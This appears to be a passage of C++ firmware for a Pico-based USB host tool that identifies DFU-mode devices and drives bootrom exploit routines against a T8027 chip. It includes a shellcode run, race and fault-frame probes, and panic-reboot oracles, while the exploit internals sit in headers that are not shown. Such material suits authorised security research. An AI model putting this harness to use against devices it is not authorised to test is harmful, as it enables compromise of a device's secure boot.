#include "usbliter8_module.h"

#include "pico/stdlib.h"
#include "hardware/dma.h"
#include "hardware/pio.h"
#include <stdio.h>
#include <string.h>

extern "C" {
#include "usbliter8/exploit.h"
#include "usbliter8/pio_usb/src/pio_usb.h"
typedef struct {
    void *pp;
    root_port_t *root;
    usb_device_t *dev;
    uint8_t maxpacket0;
} bus_t;
typedef int (*usb_executee_t)(bus_t *bus, void *ctx);
extern root_port_t pio_usb_root_port[PIO_USB_ROOT_PORT_CNT];
extern endpoint_t pio_usb_ep_pool[PIO_USB_EP_POOL_CNT];
void usb_start(void);
int usb_bus_init(void);
bool usb_bus_device_connected(void);
uint32_t usb_bus_port_status(void);
int usb_bus_reset_open_ep0(void);
int usb_bus_execute(usb_executee_t func, void *ctx, uint64_t timeout);
int bus_control_xfer(bus_t *bus, const uint8_t setup[8], uint8_t *data,
                     uint16_t data_len, bool data_in, uint32_t timeout_ms);
int bus_control_xfer_ex(bus_t *bus, const uint8_t setup[8], uint8_t *data,
                        uint16_t data_len, bool data_in, uint32_t timeout_ms,
                        uint16_t *actual_len);
}

namespace {
bool initialized = false;

struct UsbSetupRequest {
    uint8_t bmRequestType;
    uint8_t bRequest;
    uint16_t wValue;
    uint16_t wIndex;
    uint16_t wLength;
} __attribute__((packed));

struct UsbDeviceDescriptor {
    uint8_t length;
    uint8_t descriptorType;
    uint16_t usbVersion;
    uint8_t deviceClass;
    uint8_t deviceSubClass;
    uint8_t deviceProtocol;
    uint8_t maxPacketSize;
    uint16_t vid;
    uint16_t pid;
    uint16_t deviceVersion;
    uint8_t manufacturer;
    uint8_t product;
    uint8_t serial;
    uint8_t configurations;
} __attribute__((packed));

struct ProbeContext {
    UsbDeviceDescriptor descriptor{};
};

struct StringProbeContext {
    uint8_t index = 0;
    uint8_t raw[256]{};
    uint8_t length = 0;
    uint16_t preflight_actual = 0;
    uint16_t full_actual = 0;
};

int probeDescriptor(bus_t *bus, void *opaque) {
    auto *ctx = static_cast<ProbeContext *>(opaque);
    const UsbSetupRequest request{0x80, 0x06, 0x0100, 0, sizeof(ctx->descriptor)};
    return bus_control_xfer(bus, reinterpret_cast<const uint8_t *>(&request),
                            reinterpret_cast<uint8_t *>(&ctx->descriptor),
                            sizeof(ctx->descriptor), true, 250);
}

int probeStringDescriptor(bus_t *bus, void *opaque) {
    auto *ctx = static_cast<StringProbeContext *>(opaque);
    UsbSetupRequest request{0x80, 0x06,
                            static_cast<uint16_t>(0x0300 | ctx->index),
                            0, 2};
    int rc = bus_control_xfer_ex(
        bus, reinterpret_cast<const uint8_t *>(&request), ctx->raw, 2,
        true, 250, &ctx->preflight_actual);
    if (rc != 0 || ctx->preflight_actual != 2 ||
        ctx->raw[0] < 2 || ctx->raw[1] != 3) return -1;
    ctx->length = ctx->raw[0];
    request.wLength = ctx->length;
    return bus_control_xfer_ex(
        bus, reinterpret_cast<const uint8_t *>(&request), ctx->raw,
        ctx->length, true, 250, &ctx->full_actual);
}

bool isHexAscii(char value) {
    return (value >= '0' && value <= '9') ||
           (value >= 'a' && value <= 'f') ||
           (value >= 'A' && value <= 'F');
}

bool hashHexField(const char *serial, const char *marker,
                  uint16_t &length, uint64_t &hash) {
    const char *field = strstr(serial, marker);
    if (!field) return false;
    field += strlen(marker);
    const char *end = field;
    uint64_t value = UINT64_C(14695981039346656037);
    while (*end && *end != ' ') {
        if (!isHexAscii(*end)) return false;
        value ^= static_cast<uint8_t>(*end);
        value *= UINT64_C(1099511628211);
        ++end;
    }
    const size_t count = static_cast<size_t>(end - field);
    if (count == 0 || (count & 1u) != 0 || count > UINT16_MAX) return false;
    length = static_cast<uint16_t>(count);
    hash = value;
    return true;
}

void printTransferDiag() {
    root_port_t *root = &pio_usb_root_port[0];
    endpoint_t *ep0 = nullptr;
    for (int i = 0; i < PIO_USB_EP_POOL_CNT; ++i) {
        endpoint_t *candidate = &pio_usb_ep_pool[i];
        if (candidate->size && candidate->root_idx == 0 &&
            (candidate->ep_num & 0x7f) == 0) {
            ep0 = candidate;
            break;
        }
    }
    printf("PIO-USB transfer: frames=%lu root(conn=%u susp=%u ints=0x%lx err=0x%lx)\n",
           (unsigned long)pio_usb_host_get_frame_number(), root->connected,
           root->suspended, (unsigned long)root->ints,
           (unsigned long)root->ep_error);
    if (ep0) {
        printf("EP0: has=%u started=%u aborted=%u failed=%u len=%u/%u dataid=0x%02x\n",
               ep0->has_transfer, ep0->transfer_started,
               ep0->transfer_aborted, ep0->failed_count,
               ep0->actual_len, ep0->total_len, ep0->data_id);
    }
    printf("DMA0: busy=%u remaining=%lu; PIO0 ctrl=0x%lx\n",
           dma_channel_is_busy(0),
           (unsigned long)dma_hw->ch[0].transfer_count,
           (unsigned long)pio0->ctrl);
}

int identifyOnce(UsbLiter8Device &device) {
    uint16_t cpid = 0;
    bool pwnd = false;

    const int reset_rc = usb_bus_reset_open_ep0();
    if (reset_rc != 0) return reset_rc;
    const int identify_rc = device_identify(&cpid, &pwnd);
    if (identify_rc != 0) return identify_rc;

    device.cpid = cpid;
    device.pwnd = pwnd;
    return 0;
}
}  // namespace

bool usbliter8ModuleInit() {
    if (initialized) return true;

    usb_start();
    if (usb_bus_init() != 0) return false;

    initialized = true;
    return true;
}

bool usbliter8ProbeUsb(UsbDeviceIds &ids, uint32_t timeout_ms) {
    if (!initialized) return false;

    const absolute_time_t deadline = make_timeout_time_ms(timeout_ms);
    while (!usb_bus_device_connected()) {
        if (time_reached(deadline)) return false;
        sleep_ms(25);
    }

    if (usb_bus_reset_open_ep0() != 0) return false;
    ProbeContext ctx;
    const int rc = usb_bus_execute(probeDescriptor, &ctx, 750 * 1000);
    if (rc != 0) {
        printf("USB pre-DFU descriptor failed: rc=%d\n", rc);
        printTransferDiag();
        return false;
    }

    ids.vid = ctx.descriptor.vid;
    ids.pid = ctx.descriptor.pid;
    return true;
}

bool usbliter8DetectDfu(UsbLiter8Device &device, uint32_t timeout_ms) {
    if (!initialized) return false;

    // Let the target complete the disconnect/reconnect caused by AutoDFU.
    sleep_ms(500);
    const absolute_time_t deadline = make_timeout_time_ms(timeout_ms);
    bool printed_port = false;
    bool printed_transfer = false;
    int attempts = 0;
    int last_rc = -99;
    do {
        if (usb_bus_device_connected()) {
            const uint32_t status = usb_bus_port_status();
            if (!printed_port) {
                const uint32_t frame_before = pio_usb_host_get_frame_number();
                sleep_ms(20);
                const uint32_t frame_after = pio_usb_host_get_frame_number();
                // PIO-USB inverts both GPIO inputs internally. Convert the
                // SIO readings back before printing the physical line state.
                const unsigned dp = !gpio_get(12);
                const unsigned dm = !gpio_get(13);
                const unsigned line_state = (dm << 1) | dp;
                printf("PIO-USB port: initialized=%s connected=%s speed=%s suspended=%s D+=%u D-=%u\n",
                       (status & (1u << 0)) ? "yes" : "no",
                       (status & (1u << 1)) ? "yes" : "no",
                       (status & (1u << 2)) ? "FS" : "LS",
                       (status & (1u << 3)) ? "yes" : "no",
                       dp, dm);
                printf("PIO-USB timer: frames +%lu/20ms, line_state=%u (0=SE0 1=FS 2=LS 3=SE1)\n",
                       (unsigned long)(frame_after - frame_before), line_state);
                printed_port = true;
            }
            ++attempts;
            last_rc = identifyOnce(device);
            if (last_rc == 0) return true;
            if (!printed_transfer) {
                printTransferDiag();
                printed_transfer = true;
            }
        }
        sleep_ms(250);
    } while (!time_reached(deadline));

    printf("PIO-USB identify failed: attempts=%d last_rc=%d\n", attempts, last_rc);

    return false;
}

bool usbliter8IdentifyDfuOnce(UsbLiter8Device &device) {
    if (!initialized) return false;
    return identifyOnce(device) == 0;
}

bool usbliter8ReadDfuString(uint8_t index, char *ascii, uint32_t capacity) {
    if (!initialized || !ascii || capacity == 0) return false;
    StringProbeContext ctx;
    ctx.index = index;
    const int rc = usb_bus_execute(
        probeStringDescriptor, &ctx, 750 * 1000);
    if (rc != 0) return false;
    const uint32_t chars = (ctx.length - 2) / 2;
    const uint32_t copy = chars < capacity - 1 ? chars : capacity - 1;
    for (uint32_t i = 0; i < copy; ++i) ascii[i] = ctx.raw[2 + 2 * i];
    ascii[copy] = '\0';
    return true;
}

static bool readDfuGenerationSignature(
        DfuGenerationSignature &signature, bool reset_first) {
    signature = {};
    const auto fail = [&signature](uint8_t stage) {
        signature.failure_stage = stage;
        return false;
    };
    if (!initialized || (reset_first && usb_bus_reset_open_ep0() != 0)) {
        return fail(1);
    }

    StringProbeContext ctx;
    ctx.index = 1;
    const int rc = usb_bus_execute(
        probeStringDescriptor, &ctx, 750 * 1000);
    if (rc != 0) return fail(2);
    signature.descriptor_length = ctx.length;
    signature.preflight_actual = ctx.preflight_actual;
    signature.full_actual = ctx.full_actual;
    // ROM 0x1000069f8 emits " NONC:" + 32 bytes as 64 hex chars,
    // then " SNON:" + 20 bytes as 40 hex chars: 116 UTF-16LE chars,
    // hence an exact 234-byte USB string descriptor.
    if (ctx.preflight_actual != 2 || ctx.length != 234 ||
        ctx.full_actual != ctx.length || (ctx.length & 1u) != 0) {
        return fail(3);
    }

    const uint16_t chars = static_cast<uint16_t>((ctx.length - 2) / 2);
    char serial[128] = {};
    if (chars == 0 || chars >= sizeof(serial)) return fail(3);
    uint16_t logical_chars = chars;
    for (uint16_t i = 0; i < chars; ++i) {
        const uint8_t low = ctx.raw[2 + 2 * i];
        const uint8_t high = ctx.raw[3 + 2 * i];
        if (high != 0) return fail(4);
        if (low == 0) {
            logical_chars = i;
            for (uint16_t tail = i; tail < chars; ++tail) {
                if (ctx.raw[2 + 2 * tail] != 0 ||
                    ctx.raw[3 + 2 * tail] != 0) return fail(4);
            }
            break;
        }
        if (low < 0x20 || low > 0x7e) return fail(4);
        serial[i] = static_cast<char>(low);
    }
    // This is descriptor index 1, not the 202-byte iSerialNumber descriptor
    // used by Identify.  Keep those two provenance paths distinct.
    signature.serial_length = logical_chars;
    if (logical_chars != 116) return fail(4);
    serial[logical_chars] = '\0';

    const char *nonc = strstr(serial, "NONC:");
    const char *snon = strstr(serial, "SNON:");
    signature.nonc_present = nonc != nullptr;
    signature.snon_present = snon != nullptr;
    if (!nonc || !snon) return fail(5);
    if (!hashHexField(serial, "NONC:", signature.nonc_length,
                      signature.nonc_hash) ||
        !hashHexField(serial, "SNON:", signature.snon_length,
                      signature.snon_hash)) {
        return fail(6);
    }
    if (nonc != serial + 1 || snon != serial + 71 ||
        signature.nonc_length != 64 || signature.snon_length != 40) {
        return fail(7);
    }
    return true;
}

bool usbliter8ReadDfuGenerationSignature(
        DfuGenerationSignature &signature) {
    signature = {};
    return readDfuGenerationSignature(signature, true);
}

bool usbliter8ReadDfuGenerationSignatureCurrent(
        DfuGenerationSignature &signature) {
    return readDfuGenerationSignature(signature, false);
}

int usbliter8Run(UsbLiter8Device &device) {
    if (!initialized) return -1;

    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.pwnd) return 0;

    const int result = exploit_run();
    if (result == 0) device.pwnd = true;
    return result;
}

int usbliter8RunT8027Race(UsbLiter8Device &device, uint32_t abort_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;

    t8027_config_reset_default();
    t8027_config_set_abort_sof_phase_us(abort_sof_phase_us);
    return t8027_full_run();
}

int usbliter8RunT8027LongProbe(UsbLiter8Device &device,
                              uint32_t lockref_pre_us,
                              uint32_t lockref_post_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;

    t8027_config_reset_default();
    t8027_config_set_lockref_pre_us(lockref_pre_us);
    t8027_config_set_lockref_post_us(lockref_post_us);
    return t8027_post_lockref_long_irq_probe();
}

int usbliter8RunT8027LongProbeConfig(UsbLiter8Device &device,
                                    uint32_t lr_part1_iters,
                                    uint32_t lr_part2_iters,
                                    uint32_t lr_sleep_us,
                                    uint32_t lockref_pre_us,
                                    uint32_t lockref_post_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;

    t8027_config_reset_default();
    t8027_config_set_lr_geometry(lr_part1_iters, lr_part2_iters, lr_sleep_us);
    t8027_config_set_lockref_pre_us(lockref_pre_us);
    t8027_config_set_lockref_post_us(lockref_post_us);
    return t8027_post_lockref_long_irq_probe();
}

int usbliter8RunT8027ZeroProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_zero_irq_probe();
}

int usbliter8RunT8027PostSofProbe(UsbLiter8Device &device, uint32_t phase_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_sof_irq_probe(phase_us);
}

int usbliter8RunT8027FastTokenProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_token_probe();
}

int usbliter8RunT8027FastFullProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_full_probe();
}

int usbliter8RunT8027FastPreProbe(UsbLiter8Device &device,
                                 uint32_t lockref_pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_pre_probe(lockref_pre_us);
}

int usbliter8RunT8027FastPostProbe(UsbLiter8Device &device,
                                  uint32_t lockref_post_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_post_probe(lockref_post_us);
}

int usbliter8RunT8027FastResetProbe(UsbLiter8Device &device,
                                   uint32_t reset_interval_acks) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_reset_probe(reset_interval_acks);
}

int usbliter8RunT8027FastAbortRefreshProbe(UsbLiter8Device &device,
                                          uint32_t refresh_interval_acks) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_abort_refresh_probe(refresh_interval_acks);
}

int usbliter8RunT8027FastPostAbortResetProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_post_abort_reset_probe();
}

int usbliter8RunT8027FastUpstreamAbortProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_upstream_abort_probe();
}

int usbliter8RunT8027FastOut4Probe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_out4_probe();
}

int usbliter8RunT8027FastOut4Data1Probe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_out4_data1_probe();
}

int usbliter8RunT8027FastNarrowExactProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_narrow_exact_probe();
}

int usbliter8RunT8027FastZeroExactProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_zero_exact_probe();
}

int usbliter8RunT8027FastTaskcopyProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_taskcopy_probe();
}

int usbliter8RunT8027FastTaskcopyControlProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_taskcopy_control_probe();
}

int usbliter8RunT8027FastTaskcopyWatchdogProbe(UsbLiter8Device &device,
                                              bool redirect_x21) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_taskcopy_watchdog_probe(redirect_x21);
}

int usbliter8RunT8027FastTaskcopyHandlerProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_taskcopy_handler_probe();
}

bool usbliter8T8027FaultframeHardwareEnabled() {
    return t8027_faultframe_hardware_enabled();
}

int usbliter8RunT8027FaultframeProbe(UsbLiter8Device &device,
                                    bool dctl_target,
                                    uint32_t candidate) {
    if (!t8027_faultframe_hardware_enabled()) return -30;
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_faultframe_probe(dctl_target, candidate);
}

int usbliter8RunT8027FastNoSofProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_no_sof_probe();
}

int usbliter8RunT8027FastNoAbortProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_no_abort_probe();
}

int usbliter8RunT8027FastNoFrameProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_no_frame_probe();
}

int usbliter8RunT8027FastWidth8Probe(UsbLiter8Device &device) {
    return usbliter8RunT8027FastWidthProbe(device, 8);
}

int usbliter8RunT8027FastWidthProbe(UsbLiter8Device &device,
                                    uint32_t data_len) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    if (data_len < 4 || data_len > 64 || (data_len & 3) != 0) return -3;
    return t8027_post_lockref_fast_width_probe(data_len);
}

int usbliter8RunT8027FastHistoricalProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_post_lockref_fast_historical_probe();
}

int usbliter8RunT8027FastDepthProbe(UsbLiter8Device &device,
                                    uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    if (critical_depth > 4) return -3;
    return t8027_post_lockref_fast_depth_probe(critical_depth);
}

int usbliter8RunT8027FastStateProbe(UsbLiter8Device &device,
                                    uint32_t task_state) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    if (task_state > 3) return -3;
    return t8027_post_lockref_fast_state_probe(task_state);
}

int usbliter8RunT8027FastShiftProbe(UsbLiter8Device &device,
                                    int32_t task_shift) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    /* Positive 0x80 lies above the descending-DMA encoder's start. */
    if (task_shift != -128) return -3;
    return t8027_post_lockref_fast_shift_probe(task_shift);
}

int usbliter8RunT8027DirectFullProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_direct_shellcode_full_run();
}

int usbliter8RunT8027OriginalIrqProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_original_irq_full_run();
}

int usbliter8RunT8027WatchdogOracle(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reboot_oracle_run();
}

int usbliter8RunT8027WatchdogOracleState(UsbLiter8Device &device,
                                        uint32_t task_state) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reboot_oracle_run_state(task_state);
}

int usbliter8RunT8027WatchdogOracleStatePre(UsbLiter8Device &device,
                                           uint32_t task_state,
                                           uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reboot_oracle_run_state_pre(task_state, pre_us);
}

int usbliter8RunT8027WatchdogOracleStatePreShift(
        UsbLiter8Device &device, uint32_t task_state, uint32_t pre_us,
        int32_t task_shift) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reboot_oracle_run_state_pre_shift(
        task_state, pre_us, task_shift
    );
}

int usbliter8RunT8027WatchdogOracleStatePreEdge(UsbLiter8Device &device,
                                               uint32_t task_state,
                                               uint32_t pre_us,
                                               uint32_t edge_delay_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reboot_oracle_run_state_pre_edge(
        task_state, pre_us, edge_delay_us
    );
}

int usbliter8RunT8027WatchdogOracleStatePrePostdepth(
        UsbLiter8Device &device, uint32_t task_state, uint32_t pre_us,
        uint32_t delay_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reboot_oracle_run_state_pre_postdepth(
        task_state, pre_us, delay_us
    );
}

int usbliter8RunT8027WatchdogOracleStatePrePostcontext(
        UsbLiter8Device &device, uint32_t task_state, uint32_t pre_us,
        uint32_t delay_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reboot_oracle_run_state_pre_postcontext(
        task_state, pre_us, delay_us
    );
}

int usbliter8RunT8027WatchdogOracleStatePreBssQuiesce(
        UsbLiter8Device &device, uint32_t task_state, uint32_t pre_us,
        uint32_t quiesce_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reboot_oracle_run_state_pre_bss_quiesce(
        task_state, pre_us, quiesce_us
    );
}

int usbliter8RunT8027WatchdogOracleStatePreAtomic(UsbLiter8Device &device,
                                                 uint32_t task_state,
                                                 uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reboot_oracle_run_state_pre_atomic(task_state, pre_us);
}

int usbliter8RunT8027WatchdogOracleStatePreEarly(UsbLiter8Device &device,
                                                uint32_t task_state,
                                                uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reboot_oracle_run_state_pre_early(task_state, pre_us);
}

int usbliter8RunT8027WatchdogOracleStatePreDepthPrearm(
        UsbLiter8Device &device, uint32_t task_state, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reboot_oracle_run_state_pre_depth_prearm(
        task_state, pre_us
    );
}

int usbliter8RunT8027NativePanicRebootOracle(UsbLiter8Device &device,
                                             uint32_t pre_us,
                                             uint32_t task_state,
                                             bool runqueue_node,
                                             bool event_node,
                                             bool atomic_node) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_oracle(
        pre_us, task_state, runqueue_node, event_node, atomic_node
    );
}

int usbliter8RunT8027NativePanicRebootShift(UsbLiter8Device &device,
                                            uint32_t pre_us,
                                            int32_t task_shift) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_shift(pre_us, task_shift);
}

int usbliter8RunT8027NativePanicRebootShiftEvent(
        UsbLiter8Device &device, uint32_t pre_us, int32_t task_shift,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_shift_event(
        pre_us, task_shift, critical_depth);
}

int usbliter8RunT8027NativePanicRebootShiftSparseEvent(
        UsbLiter8Device &device, uint32_t pre_us, int32_t task_shift,
        uint32_t task_state, uint32_t critical_depth, uint32_t lr_gap_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_shift_sparse_event(
        pre_us, task_shift, task_state, critical_depth, lr_gap_us);
}

int usbliter8RunT8027NativePanicRebootShiftSparseEventDeferred(
        UsbLiter8Device &device, uint32_t pre_us, int32_t task_shift,
        uint32_t critical_depth, uint32_t lr_gap_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_shift_sparse_event_deferred(
        pre_us, task_shift, critical_depth, lr_gap_us);
}

int usbliter8RunT8027NativePanicRebootShiftSparseEventHead(
        UsbLiter8Device &device, uint32_t pre_us, int32_t task_shift,
        uint32_t task_state, uint32_t critical_depth, uint32_t lr_gap_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_shift_sparse_event_head(
        pre_us, task_shift, task_state, critical_depth, lr_gap_us);
}

int usbliter8RunT8027NativePanicRebootShiftSparseEventPending(
        UsbLiter8Device &device, uint32_t pre_us, int32_t task_shift,
        uint32_t task_state, uint32_t critical_depth, uint32_t lr_gap_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_shift_sparse_event_pending(
        pre_us, task_shift, task_state, critical_depth, lr_gap_us);
}

int usbliter8RunT8027NativePanicRebootShiftSparseEventPendingReset(
        UsbLiter8Device &device, uint32_t pre_us, int32_t task_shift,
        uint32_t task_state, uint32_t critical_depth, uint32_t lr_gap_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_shift_sparse_event_pending_reset(
        pre_us, task_shift, task_state, critical_depth, lr_gap_us);
}

int usbliter8RunT8027NativePanicRebootShiftSparseEventContextPendingReset(
        UsbLiter8Device &device, uint32_t pre_us, int32_t task_shift,
        uint32_t task_state, uint32_t critical_depth, uint32_t lr_gap_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_native_panic_reboot_shift_sparse_event_context_pending_reset(
            pre_us, task_shift, task_state, critical_depth, lr_gap_us);
}

int usbliter8RunT8027NativePanicRebootShiftSparseSelf(
        UsbLiter8Device &device, uint32_t pre_us, int32_t task_shift,
        uint32_t task_state, uint32_t critical_depth, uint32_t lr_gap_us,
        uint32_t abort_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_shift_sparse_self(
        pre_us, task_shift, task_state, critical_depth, lr_gap_us,
        abort_sof_phase_us);
}

int usbliter8RunT8027ShiftDepthDescriptor(
        UsbLiter8Device &device, uint32_t critical_depth,
        uint32_t delay_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    if (delay_us > 1000000) return -3;
    const int stage_rc = t8027_shift_depth_write_oracle(critical_depth);
    if (stage_rc != 0) {
